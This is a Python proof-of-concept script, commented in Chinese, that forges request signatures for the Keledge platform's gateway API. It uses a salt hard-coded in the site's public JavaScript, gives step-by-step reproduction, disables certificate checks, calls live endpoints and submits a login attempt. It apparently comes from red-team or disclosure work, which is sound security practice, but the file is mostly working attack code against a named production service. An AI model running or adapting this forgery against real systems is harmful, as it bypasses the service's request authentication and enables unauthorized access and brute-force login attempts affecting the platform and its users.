#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
可知平台（keledge）Gateway API 请求签名伪造（SHA1 + 硬编码公开盐，AppId=7 固定）
================================================================================
- 网关入口: https://gateway.keledge.com/transfer
- 盐值来源: 前端公开静态资源 token.js 的降级实现
    compatibleGetToken = str => sha1(str + 'OI2W_YeeUw%OHutldsad1xae1')
- AppId: 固定 7
- 签名算法: Token = sha1( concat + SALT )
    concat = 按 key 的【小写】排序后，以 "k=v" 直接拼接（【无 & 分隔符】）

前置条件: 无需任何账号，盐值/算法/AppId 均来自公开前端资源。
复现步骤:
  1) GET https://www.keledge.com/static/config.js 拿网关 baseUrl（=https://gateway.keledge.com/transfer）
  2) 按下面 forge() 计算 Token
  3) GET 接口把签名参数+Token 放 query；POST 接口（如 login）全部放 form body
判据:
  - 命中: HTTP 200 + body 含 "Success":true + 真实 Data
  - 签名错: HTTP 200 + {"Success":false,"Code":11,"Description":"api接口签名错误"}
  - 登录进入业务逻辑: {"Success":false,"Code":31,"Description":"用户名或密码错误"}
失败常见原因:
  - 用 "&" 连接 k=v（必须无分隔符直接拼接）
  - 排序用了大小写敏感 sort（必须 key=lambda k: k.lower()）
  - AppId 不是 7
  - POST 接口把 AppId/timestamp/Token 放 query 而业务接口从 body 读 → Code:14 "AppId不能小于等于0"
"""
import hashlib, uuid, urllib.parse, urllib.request, ssl

SALT = 'OI2W_YeeUw%OHutldsad1xae1'   # 硬编码公开盐（token.js compatibleGetToken）
BASE = 'https://gateway.keledge.com/transfer'
APP_ID = 7

def forge(params):
    """按键小写排序后 'k=v' 无分隔符直接拼接，拼盐做 sha1，返回 40 位 hex Token。"""
    concat = ''.join(f'{k}={params[k]}' for k in sorted(params.keys(), key=lambda k: k.lower()))
    return hashlib.sha1((concat + SALT).encode('utf-8')).hexdigest()

def base_params(api):
    return {
        'AccessToken': '', 'DeviceToken': '',
        'ApiName': api, 'BridgePlatformName': 'kezhi_web',
        'random': '0.00349', 'nonce': str(uuid.uuid4()),
        'AppId': APP_ID,
        'timestamp': '2026-11-11 08:15:47',   # 格式 YYYY-MM-DD HH:MM:SS
        'apiversion': '1.0', 'appversion': '1.9.0',
    }

def call(api, method='GET', extra=None):
    p = base_params(api)
    if extra:
        p.update(extra)
    p['Token'] = forge(p)
    ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
    url = BASE + api
    data = None
    if method == 'GET':
        url += '?' + urllib.parse.urlencode(p)
    else:
        # POST 接口：签名参数 + 业务参数全部放 form body
        data = urllib.parse.urlencode(p).encode()
    req = urllib.request.Request(url, data=data,
                                 headers={'User-Agent': 'Mozilla/5.0',
                                          'Content-Type': 'application/x-www-form-urlencoded'})
    r = urllib.request.urlopen(req, timeout=20, context=ctx)
    return r.status, r.read().decode('utf-8', 'replace')

if __name__ == '__main__':
    for api in ['/v1/api/history/hot-search-words', '/v1/api/organization/list']:
        s, b = call(api)
        print(f'[{s}] {api} -> {b[:300]}\n')
    # 登录（进入业务逻辑，返回 Code31 即证明签名通过）
    s, b = call('/v1/api/userinfo/login', 'POST', {'account': 'redteam_notexist', 'password': 'x123456'})
    print(f'[{s}] /v1/api/userinfo/login -> {b[:300]}')